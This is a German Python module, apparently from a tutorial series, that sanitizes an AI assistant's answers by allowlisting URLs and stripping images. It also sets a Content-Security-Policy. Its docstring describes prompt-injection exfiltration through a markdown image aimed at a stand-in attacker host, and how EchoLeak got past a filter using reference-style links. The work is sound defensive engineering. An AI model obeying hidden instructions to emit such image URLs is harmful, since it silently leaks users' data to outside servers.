"""Die Antwort prüfen, bevor sie angezeigt wird: der Weg nach draußen (Folge 7, verbessert in Folge 8).

So fließen Daten ab: Eine versteckte Anweisung bringt das Modell dazu, ein Markdown-Bild zu schreiben, etwa
![](https://angreifer.example/p?d=BESTELLUNG). Zeigt die Oberfläche Markdown als Bild an, lädt der Browser das Bild –
und schickt dabei alles, was in der Adresse steht, an fremde Server. Ohne Klick.

Folge 8: EchoLeak (Microsoft 365 Copilot, CVE-2025-32711) kam an einem Link-Filter vorbei, weil der Angriff eine
andere Markdown-Schreibweise nahm: Referenz-Links und Referenz-Bilder, also ![text][r] und weiter unten
"[r]: adresse". Unsere Prüfung aus Folge 7 suchte nach bekannten Formen. Eine Adresse ohne "https:", die mit
"//" beginnt, rutschte in so einer Referenz-Zeile durch. Darum gilt jetzt: Wir suchen nicht nach bösen Formen,
sondern lassen nur durch, was ausdrücklich erlaubt ist – jede Adresse, egal in welcher Schreibweise.
"""
import re
from dataclasses import dataclass, field
from urllib.parse import urlsplit

ERLAUBT = {"shopfix.de", "www.shopfix.de", "hilfe.shopfix.de"}

# ![text](adresse)
BILD = re.compile(r"!\[[^\]]*\]\([^)]*\)")
# Folge 8: ![text][r] oder ![text]
REF_BILD = re.compile(r"!\[[^\]]*\](?:\[[^\]]*\])?")
# Folge 8: eine Referenz-Zeile "[r]: adresse"
REF_ZEILE = re.compile(r"^[ \t]{0,3}\[([^\]]+)\]:[ \t]*<?([^\s>]+)>?.*$", re.M)
# [text](adresse)
LINK = re.compile(r"\[([^\]]*)\]\(([^)\s]*)[^)]*\)")
HTML_BILD = re.compile(r"<img\b[^>]*>", re.I)
# Folge 8: jede Adresse – mit Schema (https:, http:, ftp: …) ODER nur mit "//" davor
ADRESSE = re.compile(r"(?:\b[a-z][a-z0-9+.-]*:)?//[^\s)\]>\"']+", re.I)


@dataclass
class Geprueft:
    text: str
    entfernt: list[str] = field(default_factory=list)


def erlaubt(adresse: str) -> bool:
    """Nur https und nur Rechnernamen aus der festen Liste. "//…" ohne Schema ist nie erlaubt."""
    teile = urlsplit(adresse)
    return teile.scheme == "https" and (teile.hostname or "") in ERLAUBT


def ausgabe_pruefen(antwort: str) -> Geprueft:
    """Entfernt jedes Bild und jede Adresse, die nicht zu ShopFix führt – in jeder Schreibweise."""
    entfernt = []

    def bild_weg(m):
        entfernt.append(m.group(0))
        return "[Bild entfernt]"

    antwort = BILD.sub(bild_weg, antwort)
    antwort = HTML_BILD.sub(bild_weg, antwort)
    antwort = REF_BILD.sub(bild_weg, antwort)          # Folge 8: auch Referenz-Bilder

    def ref_zeile_pruefen(m):                           # Folge 8: "[r]: adresse" ganz entfernen
        if erlaubt(m.group(2)):
            return m.group(0)
        entfernt.append(m.group(0).strip())
        return "[Link entfernt]"

    antwort = REF_ZEILE.sub(ref_zeile_pruefen, antwort)

    def link_pruefen(m):
        if erlaubt(m.group(2)):
            return m.group(0)
        entfernt.append(m.group(0))
        return m.group(1)                              # Linktext bleibt, Adresse fällt weg

    antwort = LINK.sub(link_pruefen, antwort)

    def adresse_pruefen(m):
        if erlaubt(m.group(0)):
            return m.group(0)
        entfernt.append(m.group(0))
        return "[Link entfernt]"

    antwort = ADRESSE.sub(adresse_pruefen, antwort)
    return Geprueft(antwort, entfernt)


# Zweite Sperre im Browser: Selbst wenn ein Bild durchrutscht, lädt die Seite Bilder nur von uns selbst.
CSP = "default-src 'self'; img-src 'self'; connect-src 'self'"
